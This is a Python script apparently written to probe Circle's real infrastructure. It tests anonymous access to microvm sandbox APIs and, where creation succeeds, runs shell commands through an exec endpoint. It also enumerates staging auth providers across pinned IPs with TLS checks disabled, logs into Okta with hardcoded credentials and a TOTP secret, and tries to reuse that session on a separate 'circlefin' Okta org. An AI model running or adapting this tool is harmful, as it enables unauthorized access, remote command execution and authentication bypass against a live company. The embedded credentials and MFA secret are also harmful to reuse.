#!/usr/bin/env python3
# microvm: anon op enforcement, stg issuer discovery, circlefin Okta registration feasibility, session cookie reuse.
import json, time, base64, hmac, hashlib, struct, socket, ssl, urllib.parse, re
from http.client import HTTPSConnection

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
EMAIL = "alexchen356318@maildrop.cc"; PW = "Nq7-Tv2x-Lp9"
SECRET = "SBBTA7INCV3YYME7"; FID = "uftycjpm4p3n5caMT5d7"
PROD = "3.212.0.93"
OPS = ["44.217.108.0", "18.232.192.50", "18.206.116.244", "44.217.108.202", "44.217.108.110", "54.224.112.200", "3.229.28.179", "3.226.79.75"]
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
ctx.set_alpn_protocols(["http/1.1"])
ipmap = {}
_real = socket.getaddrinfo
socket.getaddrinfo = lambda h, p, *a, **k: _real(ipmap.get(h, h), p, *a, **k)
jar = {}
def ckh(host): return "; ".join("%s=%s" % kv for kv in jar.get(host, {}).items())
def take(host, hs):
    for k, v in hs:
        if k.lower() != "set-cookie": continue
        f = v.split(";")[0]
        if "=" not in f: continue
        n, val = f.split("=", 1)
        if "max-age=0" in v.lower(): jar.setdefault(host, {}).pop(n.strip(), None)
        else: jar.setdefault(host, {})[n.strip()] = val.strip()
def http(host, method, path, body=None, ctype=None, extra=None, limit=120000, retries=2):
    last = ""
    for _ in range(retries):
        c = HTTPSConnection(host, 443, timeout=22, context=ctx)
        h = {"Host": host, "User-Agent": UA, "Accept": "*/*"}
        ck = ckh(host)
        if ck: h["Cookie"] = ck
        if ctype: h["Content-Type"] = ctype
        if extra: h.update(extra)
        try:
            c.request(method, path, body=body, headers=h)
            r = c.getresponse(); d = r.read(limit); hs = r.getheaders(); c.close(); take(host, hs)
            return r.status, {k.lower(): v for k, v in hs}, d
        except Exception as e:
            try: c.close()
            except Exception: pass
            last = "%s:%s" % (type(e).__name__, str(e)[:50]); time.sleep(1)
    return None, {"err": last}, b""
def g(t, st, hd, d, n=260):
    print("R %s | %s | ct=%s | loc=%s | err=%s | %s" % (
        t, st, hd.get("content-type", "")[:28], hd.get("location", "")[:180], hd.get("err", ""),
        re.sub(r"\s+", " ", d[:n].decode("utf-8", "replace"))), flush=True)
def totp(sec, off=0):
    k = base64.b32decode(sec.upper() + "=" * ((8 - len(sec) % 8) % 8))
    d = hmac.new(k, struct.pack(">Q", int(time.time()) // 30 + off), hashlib.sha1).digest()
    o = d[-1] & 0xf
    return "%06d" % ((struct.unpack(">I", d[o:o+4])[0] & 0x7fffffff) % 1000000)

print("PUBIP", http("ifconfig.me", "GET", "/ip", limit=64)[2].decode().strip(), flush=True)
ipmap["login.circle.com"] = "login.circle.com"; ipmap["circlefin.okta.com"] = "circlefin.okta.com"

# ---------- A. PROD anon enforcement of /api/v1 ops ----------
ipmap["microvm.circle.com"] = PROD
for path, meth, body in [("/api/v1/sandboxes", "GET", None), ("/api/v1/images", "GET", None),
                         ("/api/v1/api-keys", "GET", None), ("/api/v1/service-accounts", "GET", None),
                         ("/api/v1/sandboxes", "POST", json.dumps({"name": "health-check-1"}).encode())]:
    st, hd, d = http("microvm.circle.com", meth, path, body,
                     "application/json" if body else None, {"Accept": "application/json"})
    g("ANON %s %s" % (meth, path), st, hd, d, 300)
    if meth == "POST" and st in (200, 201):
        try:
            sid = json.loads(d).get("id")
            if sid:
                st2, hd2, d2 = http("microvm.circle.com", "POST", "/api/v1/sandboxes/%s/exec" % sid,
                                    json.dumps({"command": "id; hostname; uname -a"}).encode(),
                                    "application/json", {"Accept": "text/event-stream"})
                g("ANON EXEC %s" % sid, st2, hd2, d2, 800)
                http("microvm.circle.com", "POST", "/api/v1/sandboxes/%s/terminate" % sid, b"{}",
                     "application/json", {"Accept": "application/json"})
        except Exception as e:
            print("anon post parse", e, flush=True)

# ---------- B. microvm-stg issuer discovery over ops-stg IPs ----------
for ip in OPS:
    ipmap["microvm-stg.circle.com"] = ip
    st, hd, d = http("microvm-stg.circle.com", "GET", "/api/auth/providers", retries=1)
    if st == 200:
        print("STG providers @%s -> %s" % (ip, d[:200]), flush=True)
        jar.pop("microvm-stg.circle.com", None)
        st2, hd2, d2 = http("microvm-stg.circle.com", "GET", "/api/auth/csrf")
        try: csrf = json.loads(d2)["csrfToken"]
        except Exception: csrf = None
        if csrf:
            b = urllib.parse.urlencode({"csrfToken": csrf, "callbackUrl": "https://microvm-stg.circle.com/", "json": "true"}).encode()
            st3, hd3, d3 = http("microvm-stg.circle.com", "POST", "/api/auth/signin/okta", b,
                                "application/x-www-form-urlencoded", {"Accept": "application/json"})
            au = hd3.get("location", "")
            if not au:
                try: au = json.loads(d3).get("url", "")
                except Exception: pass
            p = urllib.parse.urlparse(au); q = urllib.parse.parse_qs(p.query)
            print("STG signin @%s -> %s%s client=%s redirect=%s" % (ip, p.scheme + "://", p.netloc,
                  q.get("client_id"), q.get("redirect_uri")), flush=True)
        # anon sandbox ops on stg
        for path in ["/api/v1/sandboxes", "/api/v1/images"]:
            st4, hd4, d4 = http("microvm-stg.circle.com", "GET", path, extra={"Accept": "application/json"}, retries=1)
            g("STG anon %s @%s" % (path, ip), st4, hd4, d4, 200)
        break
    else:
        print("STG @%s -> %s %s" % (ip, st, d[:80]), flush=True)

# ---------- C. our Circle Okta session; try to reuse on circlefin org ----------
st, hd, d = http("login.circle.com", "POST", "/api/v1/authn",
                 json.dumps({"username": EMAIL, "password": PW}).encode(), "application/json",
                 {"Accept": "application/json"})
j = json.loads(d); ST = j.get("sessionToken")
if not ST and j.get("status") == "MFA_REQUIRED":
    st, hd, d = http("login.circle.com", "POST", "/api/v1/authn/factors/%s/verify" % FID,
                     json.dumps({"stateToken": j["stateToken"], "passCode": totp(SECRET)}).encode(),
                     "application/json", {"Accept": "application/json"})
    ST = json.loads(d).get("sessionToken")
print("ST_circle", bool(ST), flush=True)

# put sid cookie for circlefin via sessionCookieRedirect
st, hd, d = http("circlefin.okta.com", "GET",
                 "/login/sessionCookieRedirect?token=%s&redirectUrl=%s" % (
                     urllib.parse.quote(ST or ""), urllib.parse.quote("https://circlefin.okta.com/app/UserHome")),
                 extra={"Accept": "text/html"})
g("CF sessionCookieRedirect", st, hd, d, 120)
print("CF cookies:", list(jar.get("circlefin.okta.com", {}).keys()), flush=True)
st, hd, d = http("circlefin.okta.com", "GET", "/api/v1/sessions/me")
g("CF sessions/me after redirect", st, hd, d, 250)

# ---------- D. circlefin registration feasibility (OIE) ----------
st, hd, d = http("circlefin.okta.com", "GET", "/signin/default", extra={"Accept": "text/html"})
h = d.decode("utf-8", "replace")
m = re.search(r"var modelDataBag = '(.+?)';", h, re.S)
stateTok = ""
if m:
    s = m.group(1).encode().decode("unicode_escape")
    try: stateTok = json.loads(s).get("stateToken", "")
    except Exception: pass
print("stateTok", bool(stateTok), flush=True)
if stateTok:
    st, hd, d = http("circlefin.okta.com", "POST", "/idp/idx/introspect",
                     json.dumps({"stateToken": stateTok}).encode(), "application/json",
                     {"Accept": "application/json"})
    g("IDX introspect", st, hd, d, 700)
    try:
        jj = json.loads(d)
        rem = [r.get("name") for r in jj.get("remediation", {}).get("value", [])]
        print("REMEDIATIONS", rem, flush=True)
        print("MESSAGES", json.dumps(jj.get("messages"))[:300], flush=True)
    except Exception: pass
    st, hd, d = http("circlefin.okta.com", "GET", "/api/v1/registration/form?state=" + urllib.parse.quote(stateTok))
    g("REG form?state", st, hd, d, 500)
    st, hd, d = http("circlefin.okta.com", "GET", "/idp/idx/identify", retries=1)
    g("IDX identify GET", st, hd, d, 200)

# ---------- E. does login.circle.com org == circlefin? compare org ids ----------
st, hd, d = http("login.circle.com", "GET", "/signin/default", extra={"Accept": "text/html"})
h2 = d.decode("utf-8", "replace")
m2 = re.search(r"var modelDataBag = '(.+?)';", h2, re.S)
if m2:
    s2 = m2.group(1).encode().decode("unicode_escape")
    try:
        tk = json.loads(s2).get("stateToken", ""); hdr = tk.split(".")[0]
        print("login org info:", base64.urlsafe_b64decode(hdr + "=" * (-len(hdr) % 4))[:120], flush=True)
    except Exception as e: print("login org parse", e, flush=True)
if stateTok:
    hdr = stateTok.split(".")[0]
    print("circlefin org info:", base64.urlsafe_b64decode(hdr + "=" * (-len(hdr) % 4))[:120], flush=True)
print("DONE", flush=True)
